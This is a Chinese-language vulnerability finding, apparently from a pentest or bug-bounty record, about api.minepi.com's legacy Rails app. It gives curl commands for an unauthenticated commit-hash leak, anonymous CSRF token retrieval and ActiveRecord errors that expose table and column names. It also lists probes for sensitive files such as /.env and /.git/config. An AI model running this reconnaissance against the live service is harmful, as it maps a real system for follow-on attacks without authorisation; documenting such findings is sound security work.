# api.minepi.com 未认证版本锚点 + Rails 报错回显 schema

## 适用面

根路径由遗留 Rails 应用提供（页面 title `SocialChain`，会话 Cookie `_social_chain_back_session`，nginx/1.24.0 + Phusion Passenger），与新 `/v2` API 并存。两个匿名面：

1. `GET /api/pi/deployed_commit` —— 直接返回生产构建 commit；
2. `POST /referral_tokens/claim`、`POST /referrals` —— 仅做 Rails 默认 CSRF 校验，业务对象不存在时把 ActiveRecord `WHERE` 片段原样写进 JSON 报错，泄露表名/列名。

CSRF token 匿名即可从首页 `<meta name="csrf-token">` 取得，因此第 2 类对验证者没有门槛。

## 步骤 1：未认证取部署 commit

```bash
curl -sS --noproxy '*' https://api.minepi.com/api/pi/deployed_commit
```

```http
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 58
```

```json
{"commit_hash":"<40 位 hex>"}
```

判据：不带任何 Cookie / Authorization 也返回 200，且 body 只有 `commit_hash`。每次发版会变，可定时对比发现版本回滚/热更新。

## 步骤 2：匿名取会话与 CSRF token

```bash
curl -sS --noproxy '*' -c cj.txt https://api.minepi.com/ -o index.html
CSRF=$(grep -oP 'name="csrf-token" content="\K[^"]+' index.html)
```

响应 200，HTML 含：

```html
<meta name="csrf-token" content="<96~128 字符 token>" />
Set-Cookie: _social_chain_back_session=...
```

## 步骤 3：触发 ActiveRecord 报错，回显表/列名

```bash
curl -sS --noproxy '*' -b cj.txt \
  -H "X-CSRF-Token: $CSRF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'token=AAAAAAAA' \
  https://api.minepi.com/referral_tokens/claim
```

```http
HTTP/2 404
content-type: application/json
{"error":"Couldn't find ReferralToken with [WHERE `referral_tokens`.`token` = ?]"}
```

```bash
curl -sS --noproxy '*' -b cj.txt \
  -H "X-CSRF-Token: $CSRF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  https://api.minepi.com/referrals
```

```http
HTTP/2 404
{"error":"Couldn't find App with [WHERE `apps`.`disabled` = ? AND `apps`.`slug` IS NULL]"}
```

## 判据

- `deployed_commit`：HTTP 200 + `{"commit_hash":"<40 hex>"}`。
- schema 泄露：404 JSON 中出现反引号包裹的 `表名`.`列名` 与 `WHERE … = ?` 片段。
- 附带：claim 的 `404（不存在）` vs `400 {"errors":{}}`（存在）构成 ReferralToken 存在性 oracle；详见条目 `minepi-socialchain-rails-referrals-unauth-write-pii-leak`。

## 阴性对照 / 边界

- 同一 POST 不带 `X-CSRF-Token` → **422** Rails 默认页 `The change you wanted was rejected.`：拦截只在 CSRF 层，鉴权层缺失；而 CSRF token 匿名可取，所以实际无门槛。
- 不是 SQL 注入：参数化查询固定回显 `column` = ?，单引号/注释/SLEEP 不改变结构（同目标已实测阴性）。
- 静态敏感文件 `/.git/config`、`/config/database.yml`、`/db/schema.rb`、`/.env`、`/Gemfile` 均 404。
- `deployed_commit` 只是版本锚点，不代表源码可获取；本次反查公开仓库失败（源码未公开）。

## 影响与上限

- 版本锚点：把线上行为对齐到具体 commit，用于挑对应 N-day、判断回滚/灰发窗口；泄露可无限复现。
- schema 测绘：表/列名可用于后续参数名探测（Rails `find_by!` 在“NULL 字面量”与“绑定参数”两种报错间切换，可据此确定控制器真实读取的参数名）。
- 低危：不构成非预期数据访问。`/referrals` 的未认证写入与真实用户 PII 回显属另一条更高危条目，不要混算。